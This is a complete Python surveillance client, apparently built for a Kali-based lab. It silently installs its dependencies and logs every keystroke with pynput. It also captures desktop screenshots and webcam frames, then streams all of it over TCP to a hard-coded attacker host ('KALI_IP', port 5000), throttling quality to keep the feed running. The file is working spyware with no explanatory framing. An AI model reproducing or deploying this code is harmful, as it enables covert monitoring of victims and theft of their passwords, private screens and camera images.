import sys
import subprocess

# Auto-install missing third-party packages before importing them
def check_and_install_dependencies():
    packages = {
        "pillow": "PIL", 
        "pynput": "pynput", 
        "opencv-python": "cv2"
    }
    for pkg_name, import_name in packages.items():
        try:
            __import__(import_name)
        except ImportError:
            print(f"[*] Missing library '{pkg_name}'. Installing...")
            subprocess.check_call([sys.executable, "-m", "pip", "install", pkg_name])

check_and_install_dependencies()

# --- Third-party Imports ---
import io
import queue
import socket
import struct
import time
import cv2
from PIL import Image, ImageGrab
from pynput import keyboard

# Remote server configuration
KALI_IP = "192.168.233.128"
PORT = 5000

# Adaptive network control limits
MIN_QUALITY, MAX_QUALITY = 20, 75
MIN_INTERVAL, MAX_INTERVAL = 2, 15
TARGET_SEND_TIME = 1.0  # Slightly increased threshold for handling two images

key_queue = queue.Queue()


def on_press(key):
    try:
        key_queue.put(str(key.char))
    except AttributeError:
        key_queue.put(str(key))


def send_message(sock, message_type: str, payload: bytes) -> float:
    type_bytes = message_type.encode("utf-8")
    header = struct.pack("!I", len(type_bytes)) + type_bytes

    start_time = time.perf_counter()
    sock.sendall(header)
    sock.sendall(payload)
    return time.perf_counter() - start_time


def send_keys(sock):
    keys = []
    while not key_queue.empty():
        keys.append(key_queue.get_nowait())

    if keys:
        data = ",".join(keys).encode("utf-8")
        payload = struct.pack("!I", len(data)) + data
        send_message(sock, "KEY", payload)
        print(f"[+] Sent {len(keys)} key event(s)")


def send_screenshot(sock, quality: int, scale_factor: float = 0.75) -> float:
    screenshot = ImageGrab.grab()

    if scale_factor < 1.0:
        new_size = (
            int(screenshot.width * scale_factor),
            int(screenshot.height * scale_factor),
        )
        screenshot = screenshot.resize(new_size, Image.Resampling.LANCZOS)

    screenshot = screenshot.convert("RGB")

    buffer = io.BytesIO()
    screenshot.save(buffer, format="JPEG", quality=quality, optimize=True)
    image_data = buffer.getvalue()

    payload = struct.pack("!Q", len(image_data)) + image_data
    send_duration = send_message(sock, "SCREENSHOT", payload)

    kb_size = len(image_data) // 1024
    print(f"[+] Sent {kb_size} KB desktop screenshot (Q={quality}) in {send_duration:.2f}s")

    return send_duration


def send_webcam(sock, cap, quality: int = 50, scale_factor: float = 0.75) -> float:
    if not cap or not cap.isOpened():
        return 0.0

    ret, frame = cap.read()
    if not ret:
        print("[-] Failed to capture frame from webcam")
        return 0.0

    # Optional downscaling
    if scale_factor < 1.0:
        width = int(frame.shape[1] * scale_factor)
        height = int(frame.shape[0] * scale_factor)
        frame = cv2.resize(frame, (width, height), interpolation=cv2.INTER_AREA)

    # Encode directly to in-memory JPEG buffer using OpenCV
    encode_params = [int(cv2.IMWRITE_JPEG_QUALITY), quality]
    success, buffer = cv2.imencode(".jpg", frame, encode_params)

    if not success:
        return 0.0

    image_data = buffer.tobytes()
    payload = struct.pack("!Q", len(image_data)) + image_data
    send_duration = send_message(sock, "WEBCAM", payload)

    kb_size = len(image_data) // 1024
    print(f"[+] Sent {kb_size} KB webcam frame (Q={quality}) in {send_duration:.2f}s")

    return send_duration


def main():
    # Start keyboard listener
    listener = keyboard.Listener(on_press=on_press)
    listener.start()

    # Initialize webcam (Index 0 is default camera)
    cap = cv2.VideoCapture(0)
    if not cap.isOpened():
        print("[-] Warning: Could not open default camera")

    current_quality = 50
    current_interval = 5.0

    try:
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
            print(f"[*] Connecting to {KALI_IP}:{PORT}...")
            sock.connect((KALI_IP, PORT))
            print("[+] Connected successfully.")

            while True:
                # 1. Flush keystrokes
                send_keys(sock)

                # 2. Capture and send desktop screenshot
                t_screen = send_screenshot(sock, quality=current_quality)

                # 3. Capture and send webcam frame
                t_cam = send_webcam(sock, cap, quality=current_quality)

                total_send_time = t_screen + t_cam

                # 4. Adaptive latency throttling
                if total_send_time > TARGET_SEND_TIME:
                    current_quality = max(MIN_QUALITY, current_quality - 10)
                    current_interval = min(MAX_INTERVAL, current_interval + 1.5)
                    print(f"[-] High latency ({total_send_time:.2f}s). Lowering to Q={current_quality}, Delay={current_interval:.1f}s")
                elif total_send_time < (TARGET_SEND_TIME / 2):
                    current_quality = min(MAX_QUALITY, current_quality + 5)
                    current_interval = max(MIN_INTERVAL, current_interval - 0.5)

                time.sleep(current_interval)

    finally:
        # Ensure webcam hardware resource is released cleanly
        if cap and cap.isOpened():
            cap.release()


if __name__ == "__main__":
    main()